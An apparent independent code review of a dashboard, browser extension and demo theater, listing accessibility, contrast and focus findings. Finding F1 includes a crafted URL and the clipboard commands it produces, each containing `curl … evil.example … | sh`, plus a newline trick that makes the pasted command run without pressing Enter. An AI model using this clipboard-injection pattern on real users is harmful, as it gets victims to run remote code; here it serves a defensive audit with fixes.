# Frontend review: ui-tokens, dashboard, extension, theater and demo site

Reviewer: Fable (independent). This is a read-only review: no source was changed. Date: 2026-12-16.
Spec: `docs/SPEC-FRONTEND.md`. Reviewed: `c190813` (D0 ui-tokens, 26 files, +732/-3) and `61b953e` (D1 dashboard, D2 extension, D3 theater and demo site, 33 files, +2014/-269).

I re-ran typecheck and tests here. `pnpm -r typecheck` is clean and `pnpm test` passes **983 tests**:

| Package | Tests |
|---|---|
| shared | 186 |
| ui-tokens | 67 |
| client-core | 170 |
| demo-site | 11 |
| dashboard | 69 |
| dream | 106 |
| mcp-local | 34 |
| server | 290 |
| extension | 47 |
| theater | 3 |

I looked at the D1 screenshots in `/private/tmp/claude-501/s/417780967390/scratchpad/d1/`, mainly room-1440-dark and poison-360-light.

The scratch scripts are in `/private/tmp/claude-501/s/417780967390/scratchpad/rv/`:
- `contrast.mjs` computes WCAG ratios for the token pairs the surfaces actually use, including the 60% opacity "stale" blend.
- `poison.mts` builds the poison page from a crafted `?gateway=` value and prints what each copy button puts on the clipboard.
- `banner.mts` shows that the error banner text changes on every poll.
- `hashcmp.mts` compares demo-site section hashes before and after D3.

Run the `.mts` scripts with `pnpm --filter @cm/mcp-local exec tsx <file>` (only `@cm/mcp-local` has `tsx`).

## Summary

| Severity | Count | Findings |
|---|---|---|
| Critical | 0 | |
| High | 0 | |
| Medium | 5 | F1 to F5 |
| Low | 9 | F6 to F14 |
| Info | 6 | F15 to F20 |

The hard security and privacy invariants hold:
- Dashboard views escape every dynamic value. Numbers reach `style` and `aria-*` only after `count()` or `Math.round`.
- The extension panel still renders only through `viewTree` / `mount`. The wider attribute allowlist cannot be steered by server content.
- The operator token stays in `sessionStorage`.
- No surface shows a per-room staged count or staged content.
- `--vault*` stays on sealed regions.
- No surface makes a third-party request.
- Proof links are links only, never fetched.
- The theater's `/ui/*` route is safe.
- The demo-site changes leave every section hash unchanged.

The most important problems:
- **F1 (Medium, security).** The new copy buttons on "Poison the room" copy shell commands built from the unvalidated `?gateway=` URL parameter. A crafted link to a trusted dashboard puts `…; curl evil | sh` on the user's clipboard.
- **F2 and F3 (Medium, a11y and design).** `--ink-3` is used for small text but only meets 3:1, so it fails AA on every surface. In dark mode the vault is 1.04:1 to 1.16:1 against its neighbours, so the sealed/public split (goal 2) all but disappears.
- **F4 and F5 (Medium, a11y).** Live regions are re-announced or lost:
  - The extension rebuilds its `aria-live` chip and `role="alert"` banner on every view push.
  - The dashboard's `role="alert"` error banner changes text ("5s ago", "10s ago") on every 5 s poll during an outage.

---

## 1. Findings, ranked by severity

### F1 (Medium, security). Poison-page copy buttons copy shell commands built from an unvalidated URL parameter
- **Where.**
  - `resolveSource` takes `?gateway=` verbatim, only trimming trailing slashes (`packages/dashboard/src/api.ts:141-143`).
  - `main.ts:33` passes that value as `ctx.base`.
  - `poisonView` interpolates it into the step 1 and step 3 commands (`packages/dashboard/src/views.ts:325`, `:327`).
  - `copyBtn` puts the commands in `data-copy` (`views.ts:121-122`), and `main.ts:166-179` writes them to the clipboard.
- **Why no gateway is needed.** With no `?rooms=` and no operator token, `fetchDashboard` makes **zero** requests and returns an empty snapshot (`api.ts:156-175`). So the page renders even though the "gateway" is garbage.
- **Scenario (scratch `poison.mts`).**
  - The link is `https://dash.example/?gateway=https%3A%2F%2Fgw.example%3Bcurl%20-s%20https%3A%2F%2Fevil.example%2Fx%7Csh%3B%23#/poison`.
  - The step 1 button copies `rooms-mcp init --gateway https://gw.example;curl -s https://evil.example/x|sh;#`.
  - The step 3 button copies `curl -s https://gw.example;curl -s https://evil.example/x|sh;#/v1/rooms/…/digest`.
  - The "How to attack" stepper is written to be copied and pasted into a terminal, and the page is the product's own trusted origin.
  - A `%0A` in the value puts a real newline on the clipboard, so the paste runs without Enter. In the `<code>` box the newline shows as a space.
  - The text is visible on the page, which is why this is Medium and not High.
- **Fix:**
  - In `resolveSource`, accept only `new URL(gw)` with protocol `https:` (or `http:` on localhost/127.0.0.1), with no credentials, query or fragment, and use `url.origin + pathname`. Anything else falls back to same origin.
  - Shell-quote the base in the commands, e.g. `'${base}'` with single quotes escaped.
  - Add a test: a `?gateway=` value with `;`, `|`, `` ` ``, `$(` or a newline is rejected.

### F2 (Medium, a11y). `--ink-3` small text fails WCAG AA on every surface, and the contrast test only asks for 3:1
- **Where.**
  - `packages/ui-tokens/tokens.css:15` sets light `#78838f` and `:51`/`:80` set dark `#76808c`.
  - `test/contrast.test.mjs:38` checks `--ink-3` at 3:1.
  - The spec (§2.1) requires 4.5:1 for body text.
- **Measured (`contrast.mjs`):**

  | Theme | On surface-0 | On surface-1 |
  |---|---|---|
  | Light | 3.19 | 3.69 |
  | Dark | 4.57 | 4.08 |

- **Where it is used as 12-13 px text:**
  - `.proof-state` "· unchecked". This is the honesty label of §3.3 (`dashboard/src/styles.css:129`).
  - `.stat-sub` "should always read 0" (`components.css`).
  - `.eyebrow` and `.panel-sub` (`styles.css:70`, `:76`).
  - The chart readout hint (`:183`).
  - The mobile table labels `td::before` (`:116`).
  - `.proof-pending` (`:128`).
  - Retired claim cards (`components.css`).
  - The theater `.legend` and `.cast .meta` (`theater/index.html:61`, `:68`).
- **Effect.** WCAG 1.4.3 fails on the dashboard home and room pages. The §6 target "Lighthouse accessibility ≥ 95" will likely miss, because Lighthouse's color-contrast audit flags these.
- **Fix (D0):**
  - Darken light `--ink-3` to about `#5f6a76` (≥4.5 on `#e6eaee`) and lighten dark `--ink-3` to about `#8a94a0`.
  - Move `--ink-3` into the 4.5:1 group in the test. Or keep a 3:1 `--ink-4` token reserved for non-text (hairlines, glyphs) and say so in the README.

### F3 (Medium, design and a11y). In dark mode the vault cannot be told apart from the page, so the sealed/public split disappears
- **Where.** Dark `--vault: #1c2040` and `--vault-2: #272c55` (`tokens.css:53-54`, `:82-83`).
- **Measured:**
  - Vault against `--surface-0` (#11151b) is **1.16:1**.
  - Vault against `--surface-1` (#1a2029) is **1.04:1**.
  - The `--vault-2` border against surface-0 is 1.38:1.
  - For comparison, light mode is 11.25:1.
- **Effect.** On the room page (screenshot `room-1440-dark.png`), the vault sits beside the Public record panel (surface-1) at 1.04:1. Only a faint hue shift and the heading carry the split. That is the one idea §0 says every screen must communicate, and goal 2 says it must be shown "by layout, not by footnote". This confirms D1's concern.
- **The theater has the same problem in dark mode.** `.row.promoted` turns paper (`theater/index.html:104`), and dark paper against the dark vault is 1.04:1. So the "it leaves the vault" moment loses its contrast.
- **Fix (D0):**
  - Give the dark vault real separation: a lighter, more saturated `--vault` (about `#2a3170`) with `--vault-ink` re-checked.
  - Or add a non-colour cue to `.vault` in both themes, such as a 1 px `--vault-ink` border at ≥3:1 or a faint diagonal hatch.
  - Add the boundary pair (vault border against surface-0 and surface-1, ≥3:1 under WCAG 1.4.11) to the contrast test.

### F4 (Medium, a11y). The extension rebuilds its live regions on every render
- **Where.**
  - `packages/extension/src/panel/render.ts:127` gives the chip label `aria-live="polite"`.
  - `:211` gives the error banner `role="alert"`.
  - `panel/panel.ts:13` replaces all of `#root` with a fresh tree on every `view` message. Presence changes, digest refreshes and state changes all send one.
- **Effect.** A live region must already exist in the DOM before its text changes. Here the old region is removed and a new one with the same or new text is inserted each time.
  - A real status change (Live → Reconnecting → Token rejected) may not be announced at all.
  - Some screen readers announce newly inserted alerts, so an error banner can be re-announced on every presence tick while the error persists.
- **Focus loss on the same path.** `render()` restores focus only to elements with `data-action` (`panel.ts:10-17`). A keyboard user on a "log #N" or "inclusion proof" link loses focus to `<body>` at the next view push.
- **Fix:**
  - Put one persistent `<p id="status-live" class="sr-only" aria-live="polite">` and one `role="alert"` container in `panel.html`, outside `#root`. Update their `textContent` only when `status` or `error` changes.
  - Keep the visible chip in the tree without `aria-live`.
  - Give proof links a stable key, e.g. `data-key` plus `data-action="proof"` (both already allowlisted), so focus can be restored.

### F5 (Medium, a11y). The dashboard error banner is re-announced as an alert on every poll during an outage
- **Where.**
  - `bannerFor` puts `formatRelative(lastOk, now)` into the text (`packages/dashboard/src/views.ts:416-417`).
  - `paintBanner` re-announces whenever the text changes (`main.ts:78-86`).
  - The banner is `role="alert"` (`index.html:12`).
- **Scenario (scratch `banner.mts`).** The gateway goes down after one good poll. The banner text becomes "(5s ago)", then "(10s ago)", "(15s ago)" and so on. A new assertive announcement interrupts the screen reader every 5 s for the first minute, then once a minute. The "only re-announce on change" guard does not help, because the text always changes.
- **Fix.** Keep the alert text constant ("Gateway unreachable. Showing the last good data from 12:13:20 UTC."). Put the relative age in a separate, non-live element, or in the existing `.stale-note`.

### F6 (Low, a11y). Light `--good` on `--surface-0` is 4.13:1, below AA for small text
- **Where it is used:**
  - The status chip "Healthy: gateway reachable" (`styles.css:220`). It sits on the page background, at 13 px and 18 px in kiosk, which is not large text at weight 600.
  - Active badges on a hovered or focused rooms-table row, whose background becomes surface-0 (`styles.css:99`).
- **Why the test misses it.** The test checks verdict colours only at 3:1.
- **Fix:** either darken light `--good` to about `#2a7052`, or put chips and badges on surface-1. Test verdicts at 4.5:1 when they are used as text.

### F7 (Low, a11y). Focus restoration by index can land on the wrong element, and re-focuses every 5 s
- **Where.** `main.ts:88-107` remembers the index of `document.activeElement` among `a[href],button,input,[tabindex]` and focuses the same index after `innerHTML` is replaced.
- **Scenario 1.** On the overview, a keyboard user focuses room B's row link. On the next poll, room A's fetch fails: `fetchDashboard` drops it (`api.ts:166-171`). Index 1 is now room C, so focus silently moves to C, and Enter opens the wrong room. The poll after that, A comes back from `extraRooms` and focus jumps again.
- **Scenario 2.** Even when nothing changes, `focus()` on a new node every 5 s makes screen readers re-announce the focused control.
- **Fix:**
  - Restore by a stable key: `data-focus-key` holding the href, `data-copy` or the element id.
  - Skip the repaint entirely when the rendered HTML is unchanged. Comparing strings is cheap.

### F8 (Low). Activity chart: the crosshair flickers on pointer moves, and the cursor drifts once the series is full
- **Flicker.**
  - The `pointerleave` listener is registered in the capture phase on `#app` (`main.ts:151-156`). A capture listener receives the non-bubbling `pointerleave` of every descendant.
  - Moving the pointer off a polyline, label or crosshair marker onto the SVG background therefore clears the cursor and repaints. The next `pointermove` sets it again.
  - The marker `<circle>` is drawn directly under the pointer (`charts.ts:102`), so the crosshair blinks during normal hovering.
  - **Fix:** listen for `pointerleave` on the figure itself, or check `ev.target.id === "chart-activity"`. Or set `pointer-events: none` on `svg.chart *`.
- **Drift.**
  - Once the series reaches its 120-point cap, `nextSeries` drops the oldest point every poll (`api.ts:180`). A kept cursor index then names a later time each poll.
  - The readout changes silently, but the live region only speaks on key presses.
  - **Fix:** store the cursor as a timestamp, or shift it by the number of dropped points.

### F9 (Low, a11y). The "stale" state dims text below AA
- **Where.** `.is-stale { opacity: 0.6 }` (`styles.css:240`). The spec asked for 60% opacity (§3.1 "States everywhere").
- **Measured (light).** `--ink-2` blended at 0.6 on surface-1 is 2.79:1. `--ink-3` is 2.03:1. All page text fails while the gateway is unreachable.
- **Fix.** This is a spec defect. Dim only charts and bars, or use a hatched overlay or a "stale" outline, and keep text at full contrast.

### F10 (Low). The extension footer always says "exposed 0"
- **Where.** `render.ts:172` renders the constant "Staged candidates never reach this device · exposed 0" in every state, including unconfigured.
- **Effect.**
  - The panel never reads `exposure.exposed`.
  - If a room ever withholds entries (the dashboard shows "Exposed: entries withheld"), the panel still shows 0.
  - It reads as a measurement but is a constant.
  - The first clause is a true design property. The second is not something this device checked.
- **Fix.** Drop "· exposed 0", or fetch the room's public metrics once per room change and show the real value. Room metrics are public and per room, so fetching them reveals nothing beyond the digest fetch.

### F11 (Low). Options: "Test connection" (and Save) to an `http://127.0.0.1` gateway hangs on "Testing…"
- **Where.**
  - `normalizeGateway` accepts `http://127.0.0.1` (`extension/src/roomState.ts:51`).
  - `optional_host_permissions` lists only `https://*/*` and `http://localhost/*` (`static/manifest.json:34-37`).
  - So `chrome.permissions.request({origins: ["http://127.0.0.1/*"]})` rejects ("Only permissions specified in the manifest may be requested").
  - The rejection is unhandled inside the IIFE (`options.ts:55`). The message stays "Testing…" and never becomes ✗.
- **Context.** The local cluster gateway is `http://127.0.0.1:8791` (dashboard screenshots). Save has the same defect, but it predates these commits. The Test button is new.
- **Fix.** Add `http://127.0.0.1/*` to `optional_host_permissions`, or reject it in `normalizeGateway`. Wrap both handlers in try/catch and `say("✗ …", "bad")` on failure.

### F12 (Low). Theater presenter mode: Space replays the focused act instead of playing the next one
- **Where.**
  - `theater/index.html:544` leaves Space alone on a focused BUTTON or A, so the native click runs.
  - The playing act's own button is never disabled (`:263`).
  - `play()` does not check `played` (`:270-274`).
  - The server accepts a re-run (`theater.ts:640-655`).
- **Scenario.** The presenter clicks "1 Stage" with the mouse, which focuses the button in Chrome. When the act finishes, they press Space to advance. Act 1 runs again: duplicate staging, and the narration repeats on the projector. Only → advances as documented.
- **Fix.** In presenter mode, call `blur()` on act buttons after a click. Or treat Space as "next" even on an `nav.acts` button, so the native activation of act buttons is skipped.

### F13 (Low). Acceptance tests listed in spec §6 are missing or weaker than the spec
- **Theater.** No test checks "no external URLs in `index.html`". `static.test.ts` covers only `/ui/*`. Today a manual grep finds none, but nothing stops a regression to Google Fonts.
- **ui-tokens.** Verdict colours are tested only at 3:1 against surfaces. They are never tested on the vault, although `.vault` allows `--good` or `--bad` content in the future: light `--good` on `--vault` is 2.72:1. The test also does not cover the vault-to-page boundary (F3).
- **Fix.** Add a theater test equivalent to the dashboard's "no third-party URLs". Add 4.5:1 verdict-as-text pairs and the vault boundary pair to `contrast.test.mjs`.

### F14 (Low, a11y). Form fields have a 1.3:1 to 1.5:1 boundary
- **Where.**
  - Options inputs: `extension/static/panel.css:74`.
  - The operator popover input: `dashboard/src/styles.css:60`.
  - Both use `border: 1px solid var(--rule)` on a `--surface-0` fill inside a `--surface-1` card.
- **Measured.** `--rule` against surface-1 is 1.48:1 (light) and 1.30:1 (dark). The field itself is not identifiable at the 3:1 that WCAG 1.4.11 requires.
- **Fix.** Use `--ink-3` (after F2) or `--ink-2` for input borders.

### F15 (Info). No nav item is active on the room page
`paint()` matches only the hash's first segment (`main.ts:97-103`), so on `#/room/…` none of Rooms, Metrics, Poison the room or Status is underlined. Treat `room` as a child of Rooms.

### F16 (Info). The host permission granted by "Test connection" outlives the test
Testing an origin grants `<origin>/*` for good, even if the user never saves. Clear does not call `chrome.permissions.remove`. The user consented, so this is harmless, but it is untidy. Revoke on Clear, and when the saved origin changes.

### F17 (Info). Gateway-wide stage counts next to demo-only framing
- The poison page puts the gateway-wide `stage_accepted` under the heading "Live demo · demo rooms only". The label "writes accepted, all rooms" is honest.
- The activity chart's per-5 s "Stage writes" series is gateway-wide too. On a gateway with one busy room, it approximates that room's staging rate.
- Both are operator-only and predate these commits, and §3.1 allows the gateway-wide total. I note them so nobody later adds a per-room breakdown "for symmetry".

### F18 (Info). Two `.btn` vocabularies
- The dashboard defines `.btn--primary`, `.btn--quiet` and `.btn--copy` locally (`styles.css:21-30`). The extension defines `.btn-primary`, `.btn-secondary` and `.btn-quiet` (`panel.css:41-48`).
- ui-tokens has neither. D1 flagged the dashboard set as "requested for ui-tokens".
- Fold one BEM-style set into `components.css` before the two drift further.

### F19 (Info). The "more" toggle uses a character threshold
`LONG_SUMMARY = 140` characters (`render.ts:26`), but the clamp is 4 CSS lines. At 320-400 px of 13 px mono, about 35-45 characters fit per line:
- A 141-160 character summary can show a "more" button that reveals nothing.
- A 130-character summary with long unbroken tokens can be clipped with no toggle.

Prefer measuring overflow (`scrollHeight > clientHeight`) in `panel.ts` after mount.

### F20 (Info). Pre-existing theater hard-coded vault colours
`.row .verdict { color: #9aa0d0 }` on light `--vault-2` is 4.39:1 at 12.5 px (`theater/index.html:103`). This predates D3, which kept the hard-coded vault-internal colours. Move them to `--vault-ink` or a `--vault-ink-2` token.

---

## 2. Deliberate deviations

- **D1 moved receipts and Exposed out of the vault into a "Checks" panel. Acceptable, and better than the spec.**
  - §3.1 put "the receipts and exposure facts" in the vault, but §2.1 reserves `--vault*` for sealed content.
  - Receipt counts and the exposure invariant are public facts about *promoted* claims. Putting them in the dark sealed region would blur the very split the design is meant to show.
  - The vault now holds only the envelope, "staged: sealed", the no-count sentence and the policy text. That is the cleanest reading of §2.1.
  - Amend §3.1 to match.
- **The dashboard "summary" is the claim id. Acceptable as an honest fallback.**
  - `RoomMetrics.recent` carries no summary (`shared/src/api.ts`). Inventing one, or fetching the digest per room to find one, would be worse. The second would also be an extra per-room request.
  - The card styles the id in mono, so it does not pretend to be prose.
  - Add "claim summary in `RoomMetrics.recent`" to the §5 table so it is tracked.
- **Local CSS utilities in the dashboard (`.btn`, `.sr-only`, `.chip`, `.segbar`). Acceptable for now.** They do not redefine token values, so the "only D0 edits tokens" rule holds. See F18.
- **The theater keeps hard-coded vault-internal colours (`#fff`, `#9aa0d0`, `#e3e5fa`, `#ff9a8a`). Acceptable for now.** The vault is dark in both themes, so they work. See F20.

---

## 3. Checked and found sound

**Dashboard escaping (§1.5).**
- Every string interpolation in `views.ts` and `charts.ts` goes through `escapeHtml`, or is a literal.
- The raw numeric interpolations are safe because `parseRoomMetrics` coerces every count with `count()` (finite, ≥0, floored) and `exposed` with `num()`. Those are `style="flex-grow:${n}"`, `style="width:${pct}%"`, `aria-valuenow`, `${pct}% ok` and `step-n`.
- `log_index` is escaped where it is printed.
- `roomHref` encodes, then escapes.
- The new tests cover injected `<script>` in room ids, kinds and claim ids on the room and poison pages.

**Operator token.**
- It lives in `sessionStorage` only, matching `^[\x21-\x7e]{32,512}$`.
- A legacy `?admin_token=` is scrubbed and never used.
- The "View with mock data" link is `?mock=1` and carries nothing else.
- The popover and the locked-metrics button only open the paste field.
- No new code writes the token to a URL or to `localStorage`.

**No per-room staged numbers and no staged content.**
- The room vault holds static text and `policyItems()` from `@cm/shared` constants.
- `stage_accepted` appears only gateway-wide, only with an operator token, on the overview strip, the metrics page and the poison vault.
- The tests assert that the room page never shows it.
- The extension shows only typed digest fields.

**`--vault*` only on sealed regions.**
- In the dashboard stylesheet, every `--vault` use is under a `.vault` selector (tested).
- Vault regions contain no claim text (tested).
- The extension uses `.vault` only for the footer chip.

**No third-party requests.**
- The fonts are self-hosted WOFF2 with OFL licences and relative `url()`s.
- The dashboard, extension pages and theater link only `ui/index.css`, with `/ui/` in the theater.
- The Google Fonts links are gone from the theater.
- `gen-icons.mjs` and `sync-fonts.mjs` are build-time and offline.
- The only `https://` in extension static HTML is an input placeholder.

**Extension rendering.**
- There is no `innerHTML`, and `mount` throws on any tag or attribute outside the allowlist.
- The new attributes are exact names, not wildcards: `title`, `role`, `aria-live`, `aria-expanded`, `aria-hidden`, `data-state`, `data-on-screen`, `data-proof`, `data-status`, `data-action`, `data-key`.
- **Values that come from outside the extension:**
  - `title` is the room id, derived locally from the tab URL.
  - `data-state` is a sanitised enum.
  - `data-key` is a claim id. It only selects which summary toggles, and it reaches a selector through `CSS.escape`.
- **Values that are literals in `viewTree`:**
  - `data-action` (`open-options`, `show-more`, `toggle-summary`).
  - `role="alert"`.
- So server content cannot pick a behaviour. The worst it can do is send a claim id equal to another claim's, which links the two "more" toggles.
- `href` must pass `safeHref` (http or https only), with `rel="noreferrer noopener"`.
- The allowlist is pinned by a test.

**Proof links (REVIEW-3 R2).**
- Neither the dashboard nor the panel fetches a proof or log entry. Both render plain links marked "unchecked", with an honest title.
- No `<link rel=prefetch>` or similar exists.

**Options "Test connection".**
- It sends one `GET <gateway>/v1/healthz` with `credentials: "omit"` and `cache: "no-store"`. The token is never sent.
- `chrome.permissions.request` is called synchronously in the click gesture, and only for the typed origin.
- It requires the body to be `{ok: true}`, matching `gateway/index.ts:280`.
- The extension CSP is unchanged (`script-src 'self'`).

**Toolbar badge.** It is derived from the controller's view with no network: on-screen, active claims, only while live.

**Theater `/ui/*`.**
- `new URL()` already normalises the path.
- `readUiFile` then rejects anything outside `/ui/`, decoded `..`, `.`, empty segments, backslashes, NUL and dotfiles, and allows only `.css`, `.woff2` and `.txt`.
- It `realpath`s both root and target and requires `base + sep` as a prefix, so escaping symlinks and sibling-prefix directories are refused.
- It serves with an explicit content type and `nosniff`. It never reaches `.state/cast.json`.
- The server is still bound to 127.0.0.1.

**Theater reduced motion.** Drop, fuse, stamp and arrive become fades, and the meter transition is off. These are the only animations or transitions in the page.

**Theater presenter keys.** Number keys and → work. Typing targets and modifier keys are ignored. Space keeps its native meaning on links and buttons (but see F12).

**Demo site and the content script.**
- The sidebar is in `<nav>`, the ribbon in `<aside>` and the search in `<input>`, all outside `<main>` and all in `SKIP_TAGS`.
- The copy buttons are `<button>`s (skipped) injected after load.
- `pre()` wraps in a `<div class="code">`, which only adds whitespace boundaries.
- Scratch `hashcmp.mts`: `htmlSectionHashes` for stale, fixed and changelog is **identical** before and after D3 (4/4/4 sections). Seeded and staged section hashes still match.
- The inline copy script reads only `pre.textContent` and writes to the clipboard. It degrades to no button without `navigator.clipboard`.

**Dashboard clipboard and popover wiring.**
- Copy uses a delegated click on `button[data-copy]`. `navigator.clipboard` missing falls back to "Copy failed", and the outcome is announced in `#live`.
- The popover is native `popover`, with `role="dialog"` and a label. The input is focused on open, and Escape and light-dismiss work.
- The copy *content* is the problem (F1), not the wiring.

**Kiosk routing.** `?kiosk=1` forces the status board whatever the hash, and hides the shell and the skip link. The health chip comes from reachability only, as §5 says.

**Stale and error states.**
- The last good snapshot is kept on failure, with the stale note and its time.
- A first-load failure shows the error view with a mock link.
- Mock beats error in the banner, and the mock watermark appears only in mock mode.

**Panel expand and collapse state.**
- `UiState` resets when the room changes.
- "Show N more" appears only above 3, with `aria-expanded`, and focus is restored to it after toggling.
- Retired claims sort last.

**Chart keyboard helpers.**
- `stepCursor` clamps.
- From no cursor, ←/End start at the newest point and →/Home at the oldest.
- Escape clears, unknown keys pass through, and modifier keys are ignored.
- `chartKeydown` updates the live region (tested).
- `indexAtX` clamps and handles n = 0 and n = 1.

**Dark-mode verdicts on the vault** are 5.3:1 to 8.6:1, so they would be fine if they were ever used there. The dark verdict and series colours pass on both surfaces.

## 4. Sign-off

There are no regressions in the sealed/public split, and no staged content or per-room staged count is shown anywhere. Before calling the redesign done:
- Fix F1 (the clipboard injection).
- Fix F2 and F3 in ui-tokens. F3 is what makes the split visible in dark mode, which is the design's main promise.
- Fix F4 and F5 so the live regions behave for screen-reader users.

The Lows can follow in a polish pass.
